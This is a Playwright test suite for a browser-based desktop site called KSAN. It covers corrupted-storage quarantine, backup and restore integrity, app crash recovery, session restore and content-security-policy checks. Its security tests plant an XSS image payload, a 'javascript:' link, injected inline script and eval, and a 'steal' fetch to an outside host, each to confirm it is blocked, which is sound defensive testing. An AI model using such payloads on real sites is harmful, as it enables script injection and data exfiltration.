"""KSAN core tests: storage, recovery, lifecycle, security, session. Needs: pip install playwright.
Serve the site (python3 -m http.server 8765 in the site folder), then: python3 test_core.py"""
import asyncio, json, os, sys, tempfile
from playwright.async_api import async_playwright
B = os.environ.get('KSAN_URL', 'http://localhost:8765/')
INIT = "sessionStorage.setItem('archive-auth','1');sessionStorage.setItem('ksan.booted','1');localStorage.setItem('ksan.v6.welcome','1');sessionStorage.setItem('ksan.dash','1');"
R = []
def ok(name, cond, note=''):
    R.append(bool(cond)); print(('PASS ' if cond else 'FAIL ') + name + ((' — ' + str(note)[:200]) if note and not cond else ''))
async def ctx(b, seed=''):
    c = await b.new_context(viewport={'width': 1440, 'height': 900}, service_workers='block', accept_downloads=True)
    await c.add_init_script("try{if(top===self){" + INIT + "}else{sessionStorage.setItem('archive-auth','1')}}catch(e){}")
    async def rt(r): await (r.continue_() if 'localhost' in r.request.url or r.request.url[:5] in ('data:', 'blob:') else r.abort())
    await c.route('**/*', rt); pg = await c.new_page(); pg.errs = []; pg.csp = []
    pg.on('pageerror', lambda e: pg.errs.append(str(e)[:160]))
    pg.on('console', lambda m: pg.csp.append(m.text[:260]) if 'Content Security Policy' in m.text else None)
    return c, pg
async def boot(pg): await pg.goto(B + 'os.html'); await pg.wait_for_selector('.dock-item'); await pg.wait_for_timeout(700)
FILL = "(()=>{let i=0;for(const n of [200000,2000,20,1]){try{for(;;)localStorage.setItem('zz'+(i++),'x'.repeat(n))}catch(e){}}})()"
async def main():
    async with async_playwright() as p:
        b = await p.chromium.launch()
        # ---------------------------------------------------------------- storage
        c, pg = await ctx(b); await boot(pg)
        await pg.evaluate("localStorage.setItem('ksan.notes','[{\"title\":\"PRECIOUS')"); await pg.reload(); await pg.wait_for_timeout(900)
        q = await pg.evaluate("KSANStore.quarantined().map(q=>[q.key,q.raw])")
        ok('damaged record is set aside with its exact contents', q == [['ksan.notes', '[{"title":"PRECIOUS']], q)
        ok('user is told about the damaged record', 'damaged' in await pg.locator('.store-alert').inner_text())
        await pg.reload(); await pg.wait_for_timeout(700)
        ok('same damage is not set aside twice', len(await pg.evaluate("KSANStore.quarantined()")) <= 1)
        await pg.evaluate("KSAN_CORE.openApp('health')"); await pg.wait_for_timeout(700)
        ok('Health lists the damaged record', 'Damaged record: notes' in await pg.locator('.os-win[data-app=health]').inner_text())
        await c.close()
        c, pg = await ctx(b); await boot(pg); await pg.evaluate(FILL)
        r = await pg.evaluate("[KSANStore.write('ksan.tasks',[{id:'q',text:'WRITTEN WHEN FULL'}]),KSANStore.read('ksan.tasks')[0].text,KSANStore.pending()]")
        ok('write reports failure when storage is full', r[0] is False)
        ok('unsaved value stays readable in the tab', r[1] == 'WRITTEN WHEN FULL')
        ok('user is told storage is full', 'full' in (await pg.locator('.store-alert').inner_text()).lower())
        async with pg.expect_download() as d: await pg.click('.store-alert [data-e]')
        t = open(await (await d.value).path()).read(); ok('emergency backup contains the unsaved value', 'WRITTEN WHEN FULL' in t)
        await pg.evaluate("Object.keys(localStorage).filter(k=>k.startsWith('zz')).forEach(k=>localStorage.removeItem(k));KSANStore.write('ksan.x',1)")
        ok('unsaved value is saved once space is free', 'WRITTEN WHEN FULL' in (await pg.evaluate("localStorage.getItem('ksan.tasks')")) and await pg.locator('.store-alert').count() == 0)
        await c.close()
        # ---------------------------------------------------------------- backup
        c, pg = await ctx(b); await boot(pg)
        await pg.evaluate("""async()=>{KSANStore.write('ksan.shop',{items:[{id:'1',name:'Crimper'}]});KSANStore.write('ksan.assistant',{key:'SECRET-KEY-123'});
          await KSAN_CORE.idb.put('blobs',new Blob(['file body'],{type:'text/plain'}),'/home/operator/documents/t.bin');
          const db=await new Promise(r=>{const q=indexedDB.open('ksan-garage',1);q.onupgradeneeded=()=>q.result.createObjectStore('photos',{keyPath:'id',autoIncrement:true}).createIndex('car','car');q.onsuccess=()=>r(q.result)});
          await new Promise(r=>{const t=db.transaction('photos','readwrite');t.objectStore('photos').add({car:'civic',t:5,blob:new Blob(['JPEGDATA'],{type:'image/jpeg'})});t.oncomplete=r});db.close()}""")
        async with pg.expect_download() as d: await pg.evaluate("KSAN_CORE.data.exportAll(true)&&0")
        path = await (await d.value).path(); bk = open(path).read(); j = json.loads(bk)
        ok('backup leaves the API key out', 'SECRET-KEY-123' not in bk); ok('backup has a checksum, the file and the photo', j.get('sha256') and len(j['files']) == 1 and len(j['photos']) == 1)
        await c.close()
        c, pg = await ctx(b); await boot(pg)
        r = await pg.evaluate("async t=>{const r=await KSAN_CORE.data.importAll(t);const ph=await KSAN_CORE.garagePhotos();const f=await KSAN_CORE.idb.get('blobs','/home/operator/documents/t.bin');return [r.verified,KSANStore.read('ksan.shop').items[0].name,ph.length,await ph[0].blob.text(),await f.text(),(await KSAN_CORE.data.snapshots()).length]}", bk)
        ok('restore into an empty browser brings back records, photo and file', r[:5] == [True, 'Crimper', 1, 'JPEGDATA', 'file body'], r); ok('a snapshot is taken before importing', r[5] >= 1)
        r = await pg.evaluate("async t=>{await KSAN_CORE.data.importAll(t);return (await KSAN_CORE.garagePhotos()).length}", bk); ok('importing twice does not duplicate photos', r == 1, r)
        r = await pg.evaluate("t=>KSAN_CORE.data.importAll(t).then(()=>'accepted',e=>e.message)", bk.replace('Crimper', 'Crimpex')); ok('a tampered backup is refused', 'damaged' in r, r)
        old = json.dumps({'kind': 'ksan-backup', 'version': 1, 'made': '2026-12-18T00:00:00Z', 'storage': {'ksan.cat': '{"name":"Biscuit"}', 'evil': '1'}})
        r = await pg.evaluate("async t=>{await KSAN_CORE.data.importAll(t);return [KSANStore.read('ksan.cat').name,localStorage.getItem('evil')]}", old); ok('older Admin backups import; foreign keys are ignored', r == ['Biscuit', None], r)
        r = await pg.evaluate("()=>{const before=JSON.stringify(KSANStore.dump());let m='';try{KSANStore.replace({'ksan.big':'x'.repeat(6e6)},true)}catch(e){m=e.message}return [m,JSON.stringify(KSANStore.dump())===before]}"); ok('a restore that does not fit rolls back completely', 'Nothing was changed' in r[0] and r[1], r[0])
        await c.close()
        # ---------------------------------------------------------------- lifecycle
        c, pg = await ctx(b); await boot(pg)
        await pg.evaluate("KSAN_CORE.apps.calculator._r=KSAN_CORE.apps.calculator.render;KSAN_CORE.apps.calculator.render=()=>{throw new Error('boom')};KSAN_CORE.openApp('calculator')"); await pg.wait_for_timeout(300)
        ok('a crashing app shows a recovery panel', 'ran into a problem' in await pg.locator('.os-win[data-app=calculator]').inner_text())
        await pg.evaluate("void(KSAN_CORE.apps.calculator.render=KSAN_CORE.apps.calculator._r)"); await pg.click('[data-cr]'); await pg.wait_for_timeout(300)
        ok('Reload app recovers it', await pg.locator('.os-win[data-app=calculator] button').count() > 8)
        ok('the crash is recorded', (await pg.evaluate("KSANStore.read('ksan.crashes')"))[0]['msg'] == 'boom')
        await pg.evaluate("KSAN_CORE.openApp('notes')"); await pg.evaluate("KSAN_CORE.closeWin('notes')"); await pg.wait_for_timeout(350)
        ok('closing a window focuses the next one', await pg.locator('.os-win.is-front').get_attribute('data-app') == 'calculator')
        ids = await pg.evaluate("Object.keys(KSAN_CORE.apps).filter(k=>!KSAN_CORE.apps[k].hidden)"); await pg.evaluate("localStorage.removeItem('ksan.crashes')"); pg.errs.clear(); bad = []
        for i in ids:
            if i == 'command': continue   # Home is a page, not a window; test_v9 covers it
            await pg.evaluate("i=>{KSAN_CORE.openApp(i)}", i); await pg.wait_for_timeout(420)
            if not (await pg.evaluate("i=>{const w=document.querySelector('.os-win[data-app='+i+'] .win-body');return !!w&&(w.innerText.trim().length>0||!!w.querySelector('iframe,canvas,svg'))}", i)): bad.append(i)
            await pg.evaluate("i=>KSAN_CORE.closeWin(i)", i); await pg.wait_for_timeout(180)
        cr = await pg.evaluate("KSANStore.read('ksan.crashes')"); ok('all %d apps open with content and no errors' % len(ids), not bad and not cr and not pg.errs, (bad, cr, pg.errs))
        ok('no app trips the security policy', not [x for x in pg.csp if 'Injected' not in x], pg.csp[:3]); await c.close()
        # ---------------------------------------------------------------- session
        c, pg = await ctx(b); await boot(pg)
        await pg.evaluate("KSAN_CORE.openApp('notes');KSAN_CORE.openApp('calculator')"); await pg.wait_for_timeout(300); await pg.reload(); await pg.wait_for_timeout(900)
        ok('open windows come back after a reload, in order', await pg.evaluate("[...document.querySelectorAll('.os-win')].map(w=>w.dataset.app).join()") == 'notes,calculator')
        await pg.evaluate("KSANStore.write('ksan.session.booting',1)"); await pg.reload(); await pg.wait_for_timeout(900)
        ok('a start-up that never finished opens clean next time', await pg.locator('.os-win').count() == 0); await c.close()
        # ---------------------------------------------------------------- security
        c, pg = await ctx(b); await boot(pg)
        t = await pg.evaluate("KSAN_CORE.selfTest()"); ok('built-in self-test passes', all(x[1] for x in t), t)
        r = await pg.evaluate("()=>{window.x1=0;const s=document.createElement('script');s.textContent='window.x1=1';document.body.append(s);return new Promise(r=>setTimeout(()=>{let ev='blocked';try{(0,eval)('window.x1=2');ev='ran'}catch(e){}r([window.x1,ev])},20))}"); ok('inline script injection and eval are blocked', r == [0, 'blocked'], r)
        r = await pg.evaluate("fetch('https://example.com/?steal=1').then(()=>'sent',()=>'blocked')"); ok('data cannot be sent to an unlisted site', r == 'blocked')
        x = '<img src=x onerror=\\"window.pwn=1\\">'
        await pg.evaluate("x=>{const v=x.replace(/\\\\/g,'');KSANStore.write('ksan.tasks',[{id:v,text:v,done:false,created:1,prio:v,due:''}]);KSANStore.write('ksan.notes',[{id:v,title:v,body:v,t:1}]);KSANStore.write('ksan.shop',{items:[{id:v,name:v,cat:v,pri:'need',price:1,url:'javascript:pwn=1',note:v}]});KSANStore.write('ksan.contacts',[{id:v,name:v,email:v}])}", x)
        await pg.reload(); await pg.wait_for_timeout(700)
        for i in ['tasks', 'notes', 'contacts', 'planner', 'command', 'shop']: await pg.evaluate("i=>{KSAN_CORE.openApp(i)}", i); await pg.wait_for_timeout(500)
        ok('script hidden in saved data never runs', not await pg.evaluate("window.pwn||0")); await c.close()
        for f in ['index', 'desktop', 'projects', 'project-majin-cb', 'project-esp32-radar', 'majin', 'academics', 'journal', 'garage', 'shop', 'gaming', 'tv', 'admin', 'chess', 'klinux', 'os', '404', 'apps/casino/index']:
            c, pg = await ctx(b); await pg.goto(B + f + '.html?embed=1'); await pg.wait_for_timeout(700)
            if pg.csp or pg.errs: ok('page ' + f + ' runs clean under the policy', False, (pg.csp[:2], pg.errs[:2]))
            else: R.append(True)
            await c.close()
        print('18 pages checked under the policy'); c, pg = await ctx(b); await c.clear_cookies(); pg2 = await b.new_page(); await pg2.goto(B + 'os.html'); await pg2.wait_for_timeout(400); ok('not signed in: sent to the entrance', pg2.url.endswith('index.html'))
        await b.close(); print('passed', sum(R), 'of', len(R)); sys.exit(0 if all(R) else 1)
asyncio.run(main())
